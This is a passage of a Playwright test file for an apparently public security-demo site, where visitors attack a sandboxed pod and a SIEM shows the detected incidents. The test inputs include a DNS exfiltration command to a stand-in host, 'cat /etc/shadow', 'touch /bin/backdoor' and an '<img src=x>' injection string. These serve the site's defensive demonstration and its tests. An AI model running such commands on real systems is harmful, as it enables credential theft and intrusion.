    expect(await s.locator(".corr-tier--pinned .incident").evaluateAll((es) => es.map((e) => e.getAttribute("data-severity")))).toEqual(["critical", "high", "medium", "medium"]);
    // The three contained intrusions are one closed fold with a summary line, one row each.
    const contained = s.locator("details.corr-contained");
    await expect(contained.locator("summary")).toHaveText("Contained automatically by Falco + Talon (3)");
    await expect(s.locator('.incident[data-incident="c0a1b2c3d4e5f607"]')).toHaveCount(0);
    await contained.locator("summary").click();
    await expect(contained.locator(".corr-contained__line")).toContainText(/^3 intrusions caught and ended · median [\d.]+ (ms|s) to detect · [\d.]+ (ms|s) to isolate/);
    await expect(contained.locator('li[data-incident="c0a1b2c3d4e5f607"]')).toBeVisible();
    // Nine valid incidents: four pinned, three folded, two others in full; the two malformed ones are dropped.
    await expect(s.locator(".corr-older")).toHaveCount(0);
    // The live test suites' two exec incidents (three sessions), the newest of the board among them, are
    // folded into one line, closed, and listed when it is opened (ADR 0036 amendment 2026-10-06).
    const optests = s.locator("details.corr-optests");
    await expect(optests.locator("summary")).toHaveText("3 operator test-suite execs in the last 24 h");
    await expect(s.locator('.incident[data-incident^="0b5e7a10c0ffee"]')).toHaveCount(0);
    // The leaky exec incident is no test run: it stays on the board in full.
    await expect(s.locator('.incident[data-kind="exec-outside-api"]')).toHaveCount(1);
    await expect(optests.locator('[data-incident="0b5e7a10c0ffee01"]')).toBeHidden();
    await optests.locator("summary").click();
    await expect(optests.locator(".corr-older__item")).toHaveCount(2);
    await expect(optests.locator('[data-incident="0b5e7a10c0ffee01"]')).toContainText("Operator test run: exec into sandbox/sc-network-tool-0a1b2c (2 sessions)");
    await expect(optests.locator('[data-incident="0b5e7a10c0ffee02"]')).toBeVisible();

    // What the page withholds although the API sent it (ADR 0021): the title and two details of the leaky incident.
    const leaky = s.locator('[data-incident="e8ec0a7e1de0b0b0"]');
    await expect(leaky).toContainText("Exec outside the API");
    await expect(leaky.locator(".corr-step__detail--withheld")).toHaveCount(2);
    await expect(leaky).toContainText("get pods/exec on sandbox/terminal-7e57000005 not by the API, response 101");
    await expect(s).not.toContainText(/kube-system|coredns|10\.43\.|serviceaccount|k3s01|siem01/i);

    // The rule library: the coverage matrix and every rule's YAML at the commit.
    const matrix = s.locator(".corr-matrix");
    await expect(matrix.locator("thead th")).toHaveText(["Technique", "falco", "talon", "k8s-audit", "hubble", "api", "Incidents"]);
    await expect(matrix.locator('tr[data-technique="T1048.003"] td[data-n="1"]')).toHaveCount(2);
    await expect(matrix.locator('tr[data-technique="T1552.001"] .corr-cell--gap')).toHaveText("1, no rule");
    await s.locator(".corr-rulelist summary").click();
    await expect(s.locator(".corr-rule")).toHaveCount(8);
    await expect(s.locator('.corr-rule a', { hasText: "Sigma YAML" }).first()).toHaveAttribute("href", /^https:\/\/github\.com\/HubertMJ\/self-defending-portfolio\/blob\/0448cff5a1b2c3d4e5f60718293a4b5c6d7e8f90\/siem\/rules\/[a-z-]+\.yml#L1$/);

    // Links only from validated values: the repository, MITRE, the API's own JSON.
    const hrefs = await s.locator("a").evaluateAll((as) => as.map((a) => a.getAttribute("href") ?? ""));
    for (const href of hrefs) expect(href).toMatch(/^(https:\/\/github\.com\/HubertMJ\/self-defending-portfolio\/(blob|commit)\/[0-9a-f]{40}[\w./#-]*|https:\/\/attack\.mitre\.org\/techniques\/T\d{4}\/(\d{3}\/)?|\/cluster\/api\/runs\/[0-9a-f]{16}|\/cluster\/api\/correlation)$/);

    // The verify panel lists the two endpoints while they answer.
    await expect(page.locator("#verify-panel .vraw")).toContainText("curl -s https://hubertjablon.ski/cluster/api/correlation/rules");
    await page.waitForTimeout(10_000);
    expect(nonGet).toEqual([]);
    expect(problems).toEqual([]);
  });

  for (const wide of [false, true]) {
    const fonts = wide ? " (a wide font forced in)" : "";

    test(`with the SIEM section shown, the live diagram stays above the fold at 1280x720${fonts}`, async ({ page, isMobile }) => {
      test.skip(isMobile, "a desktop viewport");
      if (wide) await wideFonts(page);
      await page.setViewportSize({ width: 1280, height: 720 });
      await page.goto(SIEM);
      await expect(section(page)).toBeVisible();
      await expect(page.locator("#diagram")).toBeVisible();
      await hasNoProvenance(page);
      const m = await page.evaluate(() => ({ scrollY: window.scrollY, diagram: (document.getElementById("diagram") as HTMLElement).getBoundingClientRect().top }));
      expect(m.scrollY).toBe(0);
      expect(m.diagram).toBeLessThan(720);
    });

    test(`no horizontal scroll at 360 and 320 px with the section open${fonts}`, async ({ page }) => {
    await openSections(page);
      await allActivity(page);
      if (wide) await wideFonts(page);
      for (const width of [360, 320]) {
        await page.setViewportSize({ width, height: 780 });
        await page.goto(SIEM);
        if (wide) expect(await page.evaluate(() => getComputedStyle(document.body).fontFamily)).toContain("DejaVu Sans");
        const s = section(page);
        await expect(s.locator(".corr-matrix")).toBeVisible();
        await s.locator(".corr-contained summary").click();
        await s.locator(".corr-healthfold summary").click();
        await s.locator(".corr-rulelist summary").click();
        await nothingPastEdge(page, "#correlation .corr-scenario");
        await nothingPastEdge(page, "#correlation .corr-contained");
        await expect(s.locator(".corr-rule").first()).toBeVisible();
        await noHorizontalScroll(page);
        await nothingPastEdge(page, "#correlation .corr-tier--pinned");
        await nothingPastEdge(page, "#correlation .corr-incidents--other");
        await nothingPastEdge(page, "#correlation .corr-health");
        await nothingPastEdge(page, "#correlation .corr-rulelist");
        await expect(s.locator(".corr-lag")).toBeVisible();
        await nothingPastEdge(page, "#correlation .corr-metrics");
        await nothingPastEdge(page, "#correlation .corr-lag");
      }
    });
  }

  test("hidden while the SIEM says available:false; nothing else is shown, the numbering has no gap", async ({ page }) => {
    await openSections(page);
    const problems = guardConsole(page);
    const asked: string[] = [];
    page.on("response", (r) => {
      if (r.url().endsWith("/api/correlation")) asked.push(String(r.status()));
    });
    await page.goto(NO_SIEM);
    await expect.poll(() => asked).toEqual(["200"]);
    await expect(page.locator("#verify-panel [data-image=\"api\"]")).toContainText("0448cff");
    await expect(section(page)).toBeHidden();
    await expect(section(page).locator(".incident, .tile")).toHaveCount(0);
    expect((await numbered(page)).slice(0, 4)).toEqual(["attack", "how", "evidence", "posture"]);
    await expect(page.locator("#verify-panel")).not.toContainText("/api/correlation");
    expect(problems).toEqual([]);
  });

  test("hidden on an API without the endpoint (a JSON 404)", async ({ page }) => {
    await openSections(page);
    const problems = guardConsole(page);
    const asked = page.waitForResponse((r) => r.url().endsWith("/api/correlation"));
    await page.goto("http://127.0.0.1:4176/");
    expect((await asked).status()).toBe(404);
    await expect(page.locator("#evidence-card .evcard")).toBeVisible();
    await expect(section(page)).toBeHidden();
    expect(problems).toEqual([]);
  });

  for (const [label, body, type] of [
    ["not JSON", "<!doctype html><p>not the API</p>", "text/html"],
    ["not an object", "[1, 2, 3]", "application/json"],
    ["available as a string", JSON.stringify({ available: "true", incidents: [] }), "application/json"],
    ["truncated JSON", '{"available": true, "incidents": [', "application/json"],
  ] as const) {
    test(`hidden on a malformed answer (${label})`, async ({ page }) => {
      await openSections(page);
      const problems = guardConsole(page);
      await page.route(/\/api\/correlation$/, (route) => route.fulfill({ status: 200, contentType: type, body }));
      const asked = page.waitForResponse((r) => r.url().endsWith("/api/correlation"));
      await page.goto(SIEM);
      await asked;
      await expect(page.locator("#evidence-card .evcard")).toBeVisible();
      await expect(section(page)).toBeHidden();
      expect(problems).toEqual([]);
    });
  }

  test("?mock=1: the section from the fixtures, hidden with &mock-siem=0", async ({ page }) => {
    await openSections(page);
    await page.goto("/?mock=1");
    await expect(section(page).locator(".incident").first()).toBeVisible();
    expect(await mockCalls(page)).toContain("GET /api/correlation/rules");
    await page.goto("/?mock=1&mock-siem=0");
    await expect.poll(async () => (await mockCalls(page)).includes("GET /api/correlation")).toBe(true);
    await expect(section(page)).toBeHidden();
  });
});

test.describe("the visitor's run, told back (mock, ADR 0035 amendment: UX stage 1)", () => {
  // The mock's SIEM files a run's incidents mock-siem-delay ms (× the speed) after the event; the page
  // asks every 1.5 s while one is awaited.
  const URL = "/?mock=1&mock-speed=0.3&mock-siem-delay=3000";

  test("the strip says each step: ready, waiting for the SIEM, Talon's delete, then the SIEM's catch; Open it pulses the card", async ({ page, isMobile }) => {
    await openSections(page);
    test.setTimeout(60_000);
    const problems = guardConsole(page);
    await page.goto(URL);
    const term = page.locator("#terminal");
    const strip = term.locator(".run-strip");
    const msg = strip.locator(".run-strip__msg");
    await term.getByRole("button", { name: /Open the terminal/ }).click();
    await expect(msg).toHaveText("Pod ready. uid 10001, no network, read-only root. Type a command.", { timeout: 10_000 });
    // The banner's ready moment: "Pod starting" does not stay at the top of the output.
    await expect(term.locator(".term__out")).not.toContainText("Pod starting");
    // One polite live line outside the strip speaks each message; the strip itself is not live.
    await expect(page.locator(".run-status-live")).toHaveAttribute("aria-live", "polite");
    await expect(page.locator(".run-status-live")).toHaveText("Pod ready. uid 10001, no network, read-only root. Type a command.");
    expect(await strip.locator("[aria-live]").count()).toBe(0);

    await term.getByRole("button", { name: "nslookup sdp-<flag>.x.exfil.sdp.test." }).click();
    await expect(msg).toHaveText("Waiting for the SIEM (usually 1–3 min)…");
    // The terminal's own explanation is whole now: the sentence that points at the SIEM.
    await expect(term.locator(".term__explain").last()).toContainText("tying it to this run is the SIEM's job");
    await expect(page.locator("#correlation .corr-scenario__state")).toHaveText("waiting for the SIEM (≈2 min)…");
    await expect(term.locator('.thisrun__row[data-row="siem"] dd')).toHaveText("waiting… (usually 1–3 min)");

    await term.getByRole("button", { name: "cat /etc/shadow" }).click();
    await expect(msg).toHaveText(/^Talon deleted the pod \d+ ms later\. Session over\.$/);
    await expect(strip.getByRole("button", { name: "Watch the kill timeline" })).toBeVisible();
    await expect(strip.getByRole("button", { name: "Run again" })).toBeVisible();
    // The objective the kill paid for is amber, not a green win.
    await expect(term.locator(".term__line--costly")).toHaveText("✓ objective reached: Steal credentials — and it cost you the pod");
    await expect(term.locator('.thisrun__row[data-row="response"] dd')).toContainText("Talon: deleted the pod");

    await expect(msg).toHaveText("The SIEM caught your DNS exfil — CRITICAL. Falco never saw it.", { timeout: 15_000 });
    await expect(term.locator('.thisrun__row[data-row="siem"] dd')).toHaveText("CRITICAL — DNS exfiltration ↓");
    await expect(page.locator("#correlation .corr-scenario__state")).toContainText("found it");
    // The visitor's own incidents have their own heading above the correlation-only tier.
    const own = page.locator('#correlation .corr-tier--own .incident--own[data-kind="dns-exfil"]');
    await expect(own).toHaveCount(1);
    await expect(page.locator("#correlation .corr-tier--own .corr-tier__title")).toHaveText("From your run on this page");
    await expect(page.locator("#correlation .corr-tier--pinned .incident--own")).toHaveCount(0);

    // Away from the terminal and the board, the toast says the same, one slim line on a phone.
    await page.evaluate(() => document.getElementById("how")?.scrollIntoView({ behavior: "instant" }));
    const toast = page.locator(".run-toast");
    await expect(toast).toBeVisible();
    await expect(toast.locator(".run-toast__msg strong")).toHaveText("The SIEM caught your DNS exfil — CRITICAL.");
    expect(await toast.locator("[aria-live]").count()).toBe(0);
    if (isMobile) {
      await expect(toast.locator(".run-toast__text")).toBeHidden();
      await expect(toast.getByRole("button", { name: "Run again" })).toBeHidden();
    } else {
      await expect(toast.locator(".run-toast__msg")).toHaveText("The SIEM caught your DNS exfil — CRITICAL. Falco never saw it.");
    }
    // Its "Open it" lands on the card with its badge and title below the sticky header, pulses it,
    // and the toast has done its job.
    await toast.getByRole("link", { name: "Open it ↓" }).click();
    await expect(own).toBeInViewport();
    await expect(own).toHaveClass(/is-pulsing/);
    await expect.poll(() => page.evaluate(() => (document.querySelector(".incident--own") as HTMLElement).getBoundingClientRect().top - (document.querySelector(".site-header") as HTMLElement).getBoundingClientRect().bottom)).toBeGreaterThanOrEqual(0);
    await expect(toast).toBeHidden();
    // Followed, it stays away for that message, also away from the board again.
    await page.evaluate(() => document.getElementById("how")?.scrollIntoView({ behavior: "instant" }));
    await page.waitForTimeout(300);
    await expect(toast).toBeHidden();
    await noHorizontalScroll(page);

    // "Run again" starts the next session at once (it costs one run).
    const starts = async () => (await mockCalls(page)).filter((c) => c === "POST /api/attack/terminal").length;
    expect(await starts()).toBe(1);
    await strip.getByRole("button", { name: "Run again" }).click();
    await expect.poll(starts).toBe(2);
    await expect(term.locator("#term-input")).toBeEnabled({ timeout: 10_000 });
    expect(problems).toEqual([]);
  });

  test("the SIEM scenario's button opens the terminal with the DNS exfil picked; Enter runs it and the chip follows to 'found it'", async ({ page }) => {
    await openSections(page);
    test.setTimeout(45_000);
    await page.goto(URL);
    const scenario = page.locator("#correlation .corr-scenario");
    await expect(scenario.locator(".corr-scenario__state")).toHaveText("not run yet");
    await scenario.getByRole("button", { name: "Run it in the terminal ↑" }).click();
    const term = page.locator("#terminal");
    await expect(term).toBeInViewport();
    await expect(term.locator("#term-input")).toHaveValue("nslookup sdp-<flag>.x.exfil.sdp.test.", { timeout: 10_000 });
    await expect(term.locator('.term__chip[data-id="dns-exfil"]')).toHaveAttribute("data-suggested", "true");
    await term.locator("#term-input").press("Enter");
    await expect(scenario.locator(".corr-scenario__state")).toHaveText("waiting for the SIEM (≈2 min)…");
    await expect(scenario.locator(".corr-scenario__state")).toHaveText("found it: the CRITICAL incident is below ↓", { timeout: 15_000 });
    await expect(scenario.locator(".corr-scenario__state a")).toHaveAttribute("href", /^#incident-d[0-9a-f]{15}$/);
    // The chip's link lands on the card, its top below the sticky header: followed from the top of the
    // page (a DOM click, so nothing scrolls the board into view first).
    await page.evaluate(() => window.scrollTo({ top: 0, behavior: "instant" }));
    await scenario.locator(".corr-scenario__state a").evaluate((a) => (a as HTMLAnchorElement).click());
    const card = page.locator("#correlation .corr-tier--own .incident").first();
    await expect(card).toBeInViewport();
    await expect.poll(() => card.evaluate((e) => e.getBoundingClientRect().top - (document.querySelector(".site-header") as HTMLElement).getBoundingClientRect().bottom)).toBeGreaterThanOrEqual(0);
  });

  test("layout: beside the terminal only this run, which goes with the page (never sticky) and is never taller than the terminal, scrolling inside; the palette full width with its legend; on a phone one card above the input", async ({ page, isMobile }) => {
    await openSections(page);
    await page.goto(URL);
    const term = page.locator("#terminal");
    await term.getByRole("button", { name: /Open the terminal/ }).click();
    await expect(term.locator("#term-input")).toBeEnabled({ timeout: 10_000 });
    await expect(term.locator(".deflayer")).toHaveCount(0);
    await expect(term.locator(".term__legend li")).toHaveText(["allowed", "Falco answers", "prevented", "only the SIEM sees it"]);
    const box = async (sel: string) => (await term.locator(sel).first().boundingBox()) as { x: number; y: number; width: number; height: number };
    const grid = await box(".term__grid");
    const palette = await box(".term__palette");
    expect(palette.y).toBeGreaterThanOrEqual(grid.y + grid.height - 1);
    expect(Math.abs(palette.width - grid.width)).toBeLessThan(2);
    if (isMobile) {
      const [out, side, form] = [await box(".term__out"), await box(".thisrun"), await box(".term__form")];
      expect(side.y).toBeGreaterThanOrEqual(out.y + out.height - 1);
      expect(side.y + side.height).toBeLessThanOrEqual(form.y + 1);
      await expect(term.locator(".thisrun__body")).toBeHidden();
      await term.getByRole("button", { name: "Details" }).click();
      await expect(term.locator(".thisrun__body")).toBeVisible();
      // Opened, the details are capped and scroll inside: the input stays within reach under them.
      const body = term.locator(".thisrun__body");
      expect(await body.evaluate((e) => [getComputedStyle(e).overflowY, getComputedStyle(e).overscrollBehaviorY])).toEqual(["auto", "contain"]);
      expect(await body.evaluate((e) => e.getBoundingClientRect().height)).toBeLessThanOrEqual(Math.min(844 * 0.55, 480) + 1);
    } else {
      const [pane, side] = [await box(".term__pane"), await box(".thisrun")];
      expect(side.x).toBeGreaterThan(pane.x + pane.width - 1);
      expect(await term.locator(".term__out").evaluate((e) => e.getBoundingClientRect().height)).toBeGreaterThanOrEqual(300);
      // "This run" goes with the page: never sticky, its place in the document the same however far
      // the page is scrolled (only the tour's rail stays put); never taller than the terminal beside
      // it, scrolling inside past that, its own scroll kept from the page's (2026-10-13 c).
      const thisrun = term.locator(".thisrun");
      expect(await thisrun.evaluate((e) => getComputedStyle(e).position)).not.toBe("sticky");
      expect(await thisrun.evaluate((e) => [getComputedStyle(e).overflowY, getComputedStyle(e).overscrollBehaviorY])).toEqual(["auto", "contain"]);
      for (const cmd of ["id", "hostname", "ps", "ls -la /srv/shop", "grep Cap /proc/self/status", "touch /bin/backdoor", "id", "hostname"]) {
        await expect(term.locator(".term__send")).toBeEnabled({ timeout: 10_000 });
        await term.locator("#term-input").fill(cmd);
        await term.locator("#term-input").press("Enter");
        await expect(term.locator(".thisrun__timeline")).toContainText(cmd);
      }
      const [pane2, side2] = [await box(".term__pane"), await box(".thisrun")];
      expect(side2.y).toBeGreaterThanOrEqual(pane2.y - 1);
      expect(side2.y + side2.height).toBeLessThanOrEqual(pane2.y + pane2.height + 1);
      // Nothing scrolls it for the visitor: the newest lines arrive below, its own scroll stays at the top.
      expect(await thisrun.evaluate((e) => e.scrollTop)).toBe(0);
      const docTop = () => thisrun.evaluate((e) => Math.round(e.getBoundingClientRect().top + scrollY));
      const first = await docTop();
      for (const dy of [200, 400, 300]) {
        await page.evaluate((y) => scrollBy(0, y), dy);
        await page.waitForTimeout(50);
        expect(await docTop()).toBe(first);
      }
    }
  });

  test("on a phone the header carries a jump bar; nothing scrolls sideways at 360 and 320 px with a session and the verify details open", async ({ page }) => {
    await openSections(page);
    await allActivity(page);
    for (const width of [360, 320]) {
      await page.setViewportSize({ width, height: 760 });
      await page.goto("/?mock=1&mock-speed=0.2");
      const nav = page.locator(".site-nav");
      await expect(nav).toBeVisible();
      await expect(nav.locator("a:visible")).toHaveText(["Attack it", "SIEM", "How", "Evidence"], { useInnerText: true });
      await page.locator("#terminal").getByRole("button", { name: /Open the terminal/ }).click();
      await expect(page.locator("#term-input")).toBeEnabled({ timeout: 10_000 });
      for (const d of await page.locator("#console details.verify, #console details.console__details").all()) await d.evaluate((e) => ((e as HTMLDetailsElement).open = true));
      await noHorizontalScroll(page);
      await nothingPastEdge(page, "#terminal");
      // The console's URL bar ends in an ellipsis inside its box; what must fit is the verify body.
      await nothingPastEdge(page, "#console .verify__body");
      await nothingPastEdge(page, ".site-header");
      await nav.getByRole("link", { name: "SIEM" }).click();
      await expect(page.locator("#correlation-title")).toBeInViewport();
    }
  });

  test("reduced motion: the pulse is a steady outline, no animation", async ({ page }) => {
    await openSections(page);
    await page.emulateMedia({ reducedMotion: "reduce" });
    await page.goto("/?mock=1");
    await expect(page.locator("#correlation .incident").first()).toBeVisible();
    // Re-queried inside the page: the board may have redrawn since the locator resolved.
    const style = await page.evaluate(() => {
      const e = document.querySelector("#correlation .incident") as HTMLElement;
      e.classList.add("is-pulsing");
      const cs = getComputedStyle(e);
      return { name: cs.animationName, outline: cs.outlineStyle };
    });
    expect(style).toEqual({ name: "none", outline: "solid" });
  });

  test("opened at #correlation or #attack, the page lands there once the live parts have rendered", async ({ page }) => {
    await openSections(page);
    // Each scroll of the page, kept so a miss on a slow runner says what moved it (scrollY, the
    // title's top, the page's height, ms since the document started).
    await page.addInitScript(() => {
      const log: string[] = ((window as unknown as { __scrolls: string[] }).__scrolls = []);
      addEventListener("scroll", () => log.push(`${Math.round(performance.now())}:${Math.round(scrollY)}/${Math.round(document.getElementById("correlation-title")?.getBoundingClientRect().top ?? NaN)}/${document.documentElement.scrollHeight}`), { passive: true });
    });
    await page.goto("/?mock=1#correlation");
    await expect(page.locator("#correlation-title")).toBeInViewport({ timeout: 10_000 });
    await page.waitForTimeout(1500);
    const scrolls = await page.evaluate(() => (window as unknown as { __scrolls: string[] }).__scrolls.slice(-12).join(" "));
    await expect(page.locator("#correlation-title"), `scrolls: ${scrolls}`).toBeInViewport();
    await page.goto("/?mock=1#attack");
    await page.waitForTimeout(1500);
    await expect(page.locator("#attack-title")).toBeInViewport();
  });
});

test.describe("this session first (mock, ADR 0035 amendment 2026-10-06)", () => {
  const HISTORY_RUN = "a7c3e9f1b2d40658";
  const EXAMPLE = "d15e0f17a1b2c3d4";
  const hist = (page: Page) => page.locator("#timeline-panel");
  const board = (page: Page) => page.locator("#correlation-board");

  test("by default: the prompt and one labelled example in each list; the visitor's own run once launched", async ({ page }) => {
    await openSections(page);
    const problems = guardConsole(page);
    await page.goto("/?mock=1&mock-speed=0.2");
    await expect(page.locator('.scope__opt[data-scope="session"][aria-pressed="true"]')).toHaveCount(3);
    // The run history: the prompt to the terminal, then exactly one earlier visitor's run, labelled.
    await expect(hist(page).locator(".scope-empty")).toHaveText("Nothing from you yet — launch an attack.");
    await expect(hist(page).locator(".scope-empty a")).toHaveAttribute("href", "#attack");
    await expect(hist(page).locator(".run")).toHaveCount(1);
    await expect(hist(page).locator('.run[data-who="example"]')).toHaveAttribute("data-run", HISTORY_RUN);
    await expect(hist(page).locator(".run__who")).toHaveText("Example: an earlier visitor’s run");
    // The hero's card is the same example, after the same prompt.
    await expect(page.locator("#evidence-card .evcard")).toHaveAttribute("data-whose", "example");
    await expect(page.locator("#evidence-card .evcard__prompt")).toHaveText("Nothing from you yet — launch an attack.");
    await expect(page.locator("#evidence-card .evcard__eyebrow")).toHaveText("Example: an earlier visitor’s attack");
    // The board: the prompt, the one example (the critical DNS exfil), the rest counted behind the filter.
    await expect(board(page).locator(".scope-empty")).toContainText("Nothing from you yet");
    await expect(board(page).locator(".incident")).toHaveCount(1);
    await expect(board(page).locator(".corr-tier--example .corr-tier__title")).toHaveText("Example: from an earlier visitor’s run");
    await expect(board(page).locator(".corr-tier--example .incident")).toHaveAttribute("data-incident", EXAMPLE);
    await expect(board(page).locator(".scope-hidden")).toHaveText(/^\d+ more incidents by other visitors: show all activity, last 24 h$/);
    // The aggregates say whose they are.
    await expect(page.locator("#correlation .corr-metrics__title")).toHaveText("SOC figures · last 24 h, all visitors");
    await expect(page.locator("#hero-stats .herostats__label")).toContainText("all visitors, not only yours");
    // No earlier visitor's run on the console or the ticker.
    await expect(page.locator("#console .console__run")).toHaveCount(0);
    await expect(page.locator("#ticker .ticker__item")).toHaveCount(0);
    await expect(page.locator("#ticker .scope-empty")).toHaveText("Nothing from you yet — launch an attack.");

    await page.locator('.scenario[data-scenario="sensitive-file-read"] .btn--attack').click();
    const mine = hist(page).locator('.run[data-who="own"]');
    await expect(mine).toHaveCount(1);
    await expect(mine.locator(".run__who")).toHaveText("Your run");
    await expect(hist(page).locator('.run[data-who="example"]')).toHaveCount(0);
    await expect(hist(page).locator(".scope-empty")).toHaveCount(0);
    await expect(hist(page).locator(".scope-hidden")).toHaveText("1 run by other visitors: show all activity, last 24 h");
    await expect(mine.locator(".chip--state")).toHaveText("Finished", { timeout: 15_000 });
    await expect(page.locator("#evidence-card .evcard")).toHaveAttribute("data-whose", "own");
    await expect(page.locator("#evidence-card .evcard__eyebrow")).toHaveText("Your latest attack, as recorded");
    await expect(page.locator("#console .console__run")).toHaveAttribute("data-run", (await mine.getAttribute("data-run")) ?? "");
    await expect(page.locator("#ticker .ticker__item").first()).toBeVisible();
    // Only the visitor's run is on the ticker.
    expect(await page.locator("#ticker .ticker__text").allTextContents()).toEqual(expect.arrayContaining([expect.stringMatching(/^sensitive-file-read: /)]));
    expect((await page.locator("#ticker .ticker__text").allTextContents()).some((t) => t.startsWith("shell-in-container"))).toBe(false);
    // The tab keeps the id, for a reload.
    const id = await mine.getAttribute("data-run");
    expect(await page.evaluate(() => JSON.parse(sessionStorage.getItem("sdp:own-runs") ?? "[]"))).toEqual([id]);
    // The SIEM has nothing for it yet: the board says so and still shows its one example.
    await expect(board(page).locator(".scope-empty")).toContainText("Nothing filed for your runs yet");
    await expect(board(page).locator(".incident")).toHaveCount(1);
    expect(problems).toEqual([]);
  });

  test("All activity, last 24 h: every copy of the control moves, the history is back, and the choice is kept over a reload", async ({ page }) => {
    await openSections(page);
    await page.goto("/?mock=1");
    await expect(hist(page).locator('.run[data-who="example"]')).toHaveCount(1);
    await page.locator('#correlation .scope__opt[data-scope="all"]').click();
    await expect(page.locator('.scope__opt[data-scope="all"][aria-pressed="true"]')).toHaveCount(3);
    expect(await page.evaluate(() => localStorage.getItem("sdp:scope"))).toBe("all");
    const check = async () => {
      await expect(hist(page).locator(".run")).toHaveCount(1);
      await expect(hist(page).locator(".run[data-who]")).toHaveCount(0);
      await expect(hist(page).locator(".scope-empty, .scope-hidden")).toHaveCount(0);
      await expect(page.locator("#correlation .corr-tier--pinned .incident")).toHaveCount(3);
      await expect(page.locator("#correlation .corr-tier--example")).toHaveCount(0);
      await expect(page.locator("#ticker .ticker__item").first()).toBeVisible();
      await expect(page.locator("#evidence-card .evcard__eyebrow")).toHaveText("Latest attack, as recorded");
      await expect(page.locator("#console .console__run")).toHaveAttribute("data-run", HISTORY_RUN);
    };
    await check();
    await page.reload();
    await expect(page.locator('.scope__opt[data-scope="all"][aria-pressed="true"]')).toHaveCount(3);
    await check();
    // And back: the default view again, the key removed.
    await page.locator('#evidence .scope__opt[data-scope="session"]').click();
    await expect(hist(page).locator('.run[data-who="example"]')).toHaveCount(1);
    await expect(page.locator("#correlation .corr-tier--pinned")).toHaveCount(0);
    expect(await page.evaluate(() => localStorage.getItem("sdp:scope"))).toBeNull();
  });

  test("another visitor's live run shows labelled, then drops out of the default view when it ends", async ({ page }) => {
    await openSections(page);
    test.setTimeout(60_000);
    await page.goto("/?mock=1&mock-visitor=500&mock-speed=0.3");
    const live = hist(page).locator('.run[data-who="live"]');
    await expect(live).toHaveCount(1);
    await expect(live.locator(".run__who")).toHaveText("Someone else is attacking right now");
    const id = await live.getAttribute("data-run");
    expect(id).not.toBe(HISTORY_RUN);
    await expect(hist(page).locator('.run[data-who="example"]')).toHaveCount(0);
    await expect(page.locator("#console .console__who")).toHaveText("Someone else is attacking right now · you are watching it live");
    await expect(page.locator("#evidence-card .evcard__eyebrow")).toHaveText("Someone else is attacking right now");
    await expect(page.locator("#evidence-card .evcard")).toHaveAttribute("data-run", id ?? "");
    // Its events are on the ticker while it runs.
    await expect(page.locator("#ticker .ticker__item").first()).toBeVisible();
    // It ends: no longer live, no longer on the console; the list is back to the prompt and one example.
    await expect(live).toHaveCount(0, { timeout: 30_000 });
    await expect(page.locator("#console .console__run")).toHaveCount(0);
    await expect(hist(page).locator(".scope-empty")).toBeVisible();
    await expect(hist(page).locator(".run")).toHaveCount(1);
    await expect(hist(page).locator('.run[data-who="example"]')).toHaveCount(1);
    await expect(page.locator("#evidence-card .evcard")).toHaveAttribute("data-whose", "example");
  });

  test("after the visitor's terminal session the live run panel points to the terminal, not 'no run of yours'", async ({ page }) => {
    await openSections(page);
    await page.goto("/?mock=1&mock-speed=0.2");
    await expect(page.locator("#console .empty")).toContainText("No run of yours yet");
    await page.locator("#terminal").getByRole("button", { name: /Open the terminal/ }).click();
    await expect(page.locator("#term-input")).toBeEnabled({ timeout: 10_000 });
    await expect(hist(page).locator('.run[data-who="own"]')).toHaveCount(1);
    await expect(page.locator("#console .empty")).toHaveText("Your terminal session is told beside the terminal above; one-click attacks play out here, hop by hop.");
    await expect(page.locator("#console")).not.toContainText("No run of yours yet");
  });

  test("'show all activity' in a hidden-count line makes the choice and focuses that section's control", async ({ page }) => {
    await openSections(page);
    await page.goto("/?mock=1");
    const btn = board(page).locator('.scope-hidden button[data-scope-set="all"]');
    await expect(btn).toHaveText("show all activity, last 24 h");
    await btn.click();
    await expect(page.locator('.scope__opt[data-scope="all"][aria-pressed="true"]')).toHaveCount(3);
    await expect(page.locator('#correlation .scope__opt[data-scope="all"]')).toBeFocused();
    await expect(page.locator("#correlation .corr-tier--pinned .incident")).toHaveCount(3);
    await expect(page.locator(".scope-live")).toHaveText("Showing all activity of the last 24 hours, every visitor's.");
  });

  test("on a phone the history's connection line is a dot and 'live', on one line", async ({ page }) => {
    await openSections(page);
    await page.setViewportSize({ width: 360, height: 760 });
    await page.goto("/?mock=1");
    const conn = page.locator("#timeline-conn");
    await expect(conn).toHaveAttribute("data-state", "open");
    await expect(conn.locator(".conn__text")).toContainText("live");
    // Both boxes read in one frame: two separate reads can straddle a layout shift above the line.
    const offset = () =>
      conn.evaluate((e) => {
        const mid = (s: string) => {
          const r = e.querySelector(s)!.getBoundingClientRect();
          return r.top + r.height / 2;
        };
        return Math.abs(mid(".conn__dot") - mid(".conn__text"));
      });
    await expect.poll(offset).toBeLessThan(6);
  });

    test("a reload keeps the tab's own runs: their incidents under the own tier, no example; a bad id is ignored", async ({ page }) => {
    await openSections(page);
    await page.addInitScript(() => sessionStorage.setItem("sdp:own-runs", JSON.stringify(["7e57000000000001", "<img src=x>", 42])));
    await page.goto("/?mock=1");
    await expect(board(page).locator(".corr-tier--own .corr-tier__title")).toHaveText("From your run on this page");
    await expect(board(page).locator(".corr-tier--own .incident")).toHaveCount(3);
    expect(await board(page).locator(".incident").evaluateAll((es) => es.every((e) => e.closest(".corr-tier--own")))).toBe(true);
    await expect(board(page).locator(".corr-tier--example, .scope-empty")).toHaveCount(0);
    // The scenario chip still finds this tab's DNS exfil.
    await expect(page.locator("#correlation .corr-scenario__state")).toHaveAttribute("data-phase", "found");
  });

  for (const width of [360, 320]) {
    test(`the SIEM evidence is one line of counts behind the card's Details, its ids folded as chips, the raw JSON wrapped; nothing scrolls sideways at ${width} px`, async ({ page }) => {
    await openSections(page);
      await page.setViewportSize({ width, height: 760 });
      await page.goto("/?mock=1");
      const card = board(page).locator(`.incident[data-incident="${EXAMPLE}"]`);
      const ev = card.locator("details.incident__evidence");
      await expect(ev.locator("summary")).toBeHidden();
      await card.locator("details.incident__details > summary").click();
      await expect(ev.locator("summary")).toHaveText("Evidence: 1 finding · 1 document show IDs");
      await expect(ev.locator(".idchip").first()).toBeHidden();
      await expect(page.locator("#correlation")).not.toContainText("SIEM evidence:");
      await ev.locator("summary").click();
      await expect(ev.locator(".idchip code")).toHaveText(["8f0e6c1e-0d6b-4f7e-9a51-2b7f3c4d5e6f", "Zx3kQ5gBf2mP0aL1rT9e"]);
